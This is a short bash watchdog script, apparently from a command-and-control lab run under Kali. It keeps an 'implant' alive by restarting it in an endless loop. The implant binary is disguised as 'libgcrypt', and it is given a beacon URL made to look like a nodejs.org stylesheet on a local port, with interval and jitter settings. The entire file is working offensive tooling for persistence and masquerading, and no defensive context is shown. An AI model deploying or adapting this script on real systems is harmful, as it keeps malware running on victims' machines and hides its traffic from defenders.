#!/usr/bin/env bash
# Respawns the implant if it exits or is killed. Launched by `run-in-kali.sh bg`.
set -uo pipefail
cd "$(dirname "$0")"

SUPPORT="http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"
mkdir -p logs

echo "$(date -Is) watchdog up (pid $$)" >> logs/watchdog.log
while true; do
  echo "$(date -Is) implant start" >> logs/implant.log
  SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1 >> logs/implant.log 2>&1
  rc=$?
  echo "$(date -Is) implant exited rc=$rc; restarting in 2s" >> logs/implant.log
  sleep 2
done
